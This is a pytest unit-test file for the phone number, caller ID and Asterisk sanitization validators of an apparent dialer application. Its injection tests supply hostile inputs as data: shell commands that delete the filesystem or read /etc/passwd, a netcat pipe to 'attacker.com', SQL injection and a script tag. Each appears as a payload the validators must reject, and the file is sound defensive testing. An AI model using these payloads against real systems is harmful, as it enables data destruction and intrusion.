"""
Unit tests for input validation functions.

Tests phone number validation, caller ID validation, and sanitization.
"""

import pytest
import sys
import os

# Add project root to path for imports
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from core.dialer import (
    validate_phone_number,
    validate_caller_id,
    sanitize_for_asterisk,
    InputValidationError,
)

# Note: pytest import warning is expected - pytest must be installed to run tests


class TestValidPhoneNumbers:
    """Test valid phone number formats."""

    def test_valid_10_digit_phone(self):
        """Test 10-digit US phone number."""
        is_valid, normalized, error = validate_phone_number("5551234567")
        assert is_valid is True
        assert normalized == "5551234567"
        assert error == "OK"

    def test_valid_11_digit_phone_with_country_code(self):
        """Test 11-digit US phone with country code (1)."""
        is_valid, normalized, error = validate_phone_number("15551234567")
        assert is_valid is True
        assert normalized == "5551234567"  # Country code stripped
        assert error == "OK"

    def test_valid_15_digit_international(self):
        """Test 15-digit international phone number."""
        # 15 digits is the maximum allowed
        is_valid, normalized, error = validate_phone_number("123456789012345")
        assert is_valid is True
        assert len(normalized) == 15

    def test_valid_phone_with_formatting(self):
        """Test phone number with common formatting."""
        test_cases = [
            ("(555) 123-4567", "5551234567"),
            ("555-123-4567", "5551234567"),
            ("555.123.4567", "5551234567"),
            ("555 123 4567", "5551234567"),
            ("+1 555 123 4567", "5551234567"),
        ]
        for raw_phone, expected_normalized in test_cases:
            is_valid, normalized, error = validate_phone_number(raw_phone)
            assert is_valid is True, f"Failed for {raw_phone}"
            assert normalized == expected_normalized, (
                f"Failed normalization for {raw_phone}"
            )

    def test_valid_international_formats(self):
        """Test valid international phone formats."""
        # 12-digit international
        is_valid, normalized, error = validate_phone_number("447911123456")
        assert is_valid is True
        assert len(normalized) == 12


class TestInvalidPhoneNumbers:
    """Test invalid phone number detection."""

    def test_phone_too_short(self):
        """Test phone number with too few digits."""
        is_valid, normalized, error = validate_phone_number("555123456")  # 9 digits
        assert is_valid is False
        assert "digits" in error.lower()

    def test_phone_too_long(self):
        """Test phone number with too many digits."""
        is_valid, normalized, error = validate_phone_number(
            "1234567890123456"
        )  # 16 digits
        assert is_valid is False
        assert "digits" in error.lower()

    def test_phone_with_letters(self):
        """Test phone number containing letters is handled."""
        # Letters are stripped during normalization, leaving only digits
        is_valid, normalized, error = validate_phone_number("555ABC4567")
        # Letters are stripped, leaving only 7 digits - too short
        assert is_valid is False
        assert "digits" in error.lower()

    def test_phone_empty(self):
        """Test empty phone number."""
        is_valid, normalized, error = validate_phone_number("")
        assert is_valid is False
        assert "empty" in error.lower()

    def test_phone_none(self):
        """Test None phone number."""
        # Test that None is handled (type: ignore for test)
        is_valid, normalized, error = validate_phone_number(None)  # type: ignore[arg-type]
        assert is_valid is False

    def test_phone_injection_semicolon(self):
        """Test phone with semicolon injection attempt."""
        is_valid, normalized, error = validate_phone_number("5551234567;rm -rf /")
        assert is_valid is False
        # Either invalid chars or malformed pattern
        assert is_valid is False

    def test_phone_injection_pipe(self):
        """Test phone with pipe injection attempt."""
        is_valid, normalized, error = validate_phone_number(
            "5551234567|cat /etc/passwd"
        )
        assert is_valid is False

    def test_phone_injection_backtick(self):
        """Test phone with backtick injection attempt."""
        is_valid, normalized, error = validate_phone_number("5551234567`whoami`")
        assert is_valid is False

    def test_phone_injection_dollar_paren(self):
        """Test phone with $() injection attempt."""
        is_valid, normalized, error = validate_phone_number("5551234567$(rm -rf /)")
        assert is_valid is False

    def test_phone_injection_newline(self):
        """Test phone with newline injection attempt."""
        is_valid, normalized, error = validate_phone_number("5551234567\nmalicious")
        assert is_valid is False


class TestValidCallerId:
    """Test valid caller ID formats."""

    def test_valid_e164_format(self):
        """Test E.164 format caller ID."""
        is_valid, error = validate_caller_id("+15551234567")
        assert is_valid is True
        assert error == "OK"

    def test_valid_us_10_digit(self):
        """Test 10-digit US caller ID."""
        is_valid, error = validate_caller_id("5551234567")
        assert is_valid is True
        assert error == "OK"

    def test_valid_us_11_digit(self):
        """Test 11-digit US caller ID with country code."""
        is_valid, error = validate_caller_id("15551234567")
        assert is_valid is True
        assert error == "OK"

    def test_empty_caller_id_allowed(self):
        """Test empty caller ID is allowed (uses default)."""
        is_valid, error = validate_caller_id("")
        assert is_valid is True
        assert error == "OK"

    def test_international_e164(self):
        """Test international E.164 format."""
        is_valid, error = validate_caller_id("+447911123456")
        assert is_valid is True


class TestInvalidCallerId:
    """Test invalid caller ID detection."""

    def test_caller_id_injection_semicolon(self):
        """Test caller ID with semicolon injection."""
        is_valid, error = validate_caller_id("5551234567;echo pwned")
        assert is_valid is False

    def test_caller_id_injection_pipe(self):
        """Test caller ID with pipe injection."""
        is_valid, error = validate_caller_id("5551234567|rm -rf /")
        assert is_valid is False

    def test_caller_id_injection_backtick(self):
        """Test caller ID with backtick injection."""
        is_valid, error = validate_caller_id("`whoami`@attacker.com")
        assert is_valid is False

    def test_caller_id_injection_newline(self):
        """Test caller ID with newline injection."""
        is_valid, error = validate_caller_id("5551234567\n5559999999")
        assert is_valid is False

    def test_caller_id_invalid_format(self):
        """Test caller ID with invalid format."""
        is_valid, error = validate_caller_id("invalid-caller-id")
        assert is_valid is False
        assert "invalid" in error.lower()


class TestSanitizeForAsterisk:
    """Test sanitize_for_asterisk function."""

    def test_sanitize_clean_phone(self):
        """Test sanitization of clean phone number."""
        result = sanitize_for_asterisk("+15551234567", "phone")
        assert result == "+15551234567"

    def test_sanitize_empty_string(self):
        """Test sanitization of empty string."""
        result = sanitize_for_asterisk("")
        assert result == ""

    def test_sanitize_clean_extension(self):
        """Test sanitization of clean extension."""
        result = sanitize_for_asterisk("ext-1000", "extension")
        assert result == "ext-1000"

    def test_sanitize_clean_context(self):
        """Test sanitization of clean context."""
        result = sanitize_for_asterisk("sonus-bot", "context")
        assert result == "sonus-bot"

    def test_sanitize_rejects_semicolon_in_phone(self):
        """Test sanitization rejects semicolon in phone."""
        with pytest.raises(InputValidationError):
            sanitize_for_asterisk("5551234567;rm", "phone")

    def test_sanitize_rejects_pipe_in_phone(self):
        """Test sanitization rejects pipe in phone."""
        with pytest.raises(InputValidationError):
            sanitize_for_asterisk("5551234567|cat", "phone")

    def test_sanitize_rejects_backtick(self):
        """Test sanitization rejects backtick."""
        with pytest.raises(InputValidationError):
            sanitize_for_asterisk("`whoami`", "extension")

    def test_sanitize_rejects_dollar_paren(self):
        """Test sanitization rejects $()."""
        with pytest.raises(InputValidationError):
            sanitize_for_asterisk("$(whoami)", "extension")

    def test_sanitize_rejects_ampersand_ampersand(self):
        """Test sanitization rejects &&."""
        with pytest.raises(InputValidationError):
            sanitize_for_asterisk("hello&&rm", "extension")

    def test_sanitize_rejects_newline(self):
        """Test sanitization rejects newline."""
        with pytest.raises(InputValidationError):
            sanitize_for_asterisk("hello\nworld", "extension")

    def test_sanitize_rejects_quotes(self):
        """Test sanitization rejects quotes."""
        with pytest.raises(InputValidationError):
            sanitize_for_asterisk("hello'world", "extension")

        with pytest.raises(InputValidationError):
            sanitize_for_asterisk('hello"world', "extension")

    def test_sanitize_rejects_non_string(self):
        """Test sanitization rejects non-string input."""
        with pytest.raises(InputValidationError) as exc_info:
            sanitize_for_asterisk(12345, "phone")  # type: ignore[arg-type]
        assert "must be a string" in str(exc_info.value).lower()

    def test_sanitize_rejects_malformed_phone(self):
        """Test sanitization rejects malformed phone."""
        with pytest.raises(InputValidationError):
            sanitize_for_asterisk("555-abc-1234", "phone")


class TestInjectionPatterns:
    """Test various injection attack patterns are blocked."""

    @pytest.mark.parametrize(
        "malicious_input",
        [
            "5551234567; rm -rf /",
            "5551234567 && cat /etc/passwd",
            "5551234567 | nc attacker.com 4444",
            "5551234567`whoami`",
            "5551234567$(id)",
            "5551234567\n5559999999",
            "5551234567\r\n5559999999",
            "5551234567' OR '1'='1",
            '5551234567" OR "1"="1',
            "5551234567<script>alert(1)</script>",
            "5551234567${IFS}rm${IFS}-rf${IFS}/",
        ],
    )
    def test_injection_blocked_in_phone(self, malicious_input):
        """Test various injection patterns are blocked in phone numbers."""
        is_valid, normalized, error = validate_phone_number(malicious_input)
        assert is_valid is False, f"Injection pattern not blocked: {malicious_input}"

    @pytest.mark.parametrize(
        "malicious_input",
        [
            "; rm -rf /",
            "&& cat /etc/passwd",
            "| nc attacker.com 4444",
            "`whoami`",
            "$(id)",
            "' OR '1'='1",
            '" OR "1"="1',
            "<script>alert(1)</script>",
        ],
    )
    def test_injection_blocked_in_caller_id(self, malicious_input):
        """Test various injection patterns are blocked in caller ID."""
        is_valid, error = validate_caller_id(malicious_input)
        assert is_valid is False, f"Injection pattern not blocked: {malicious_input}"
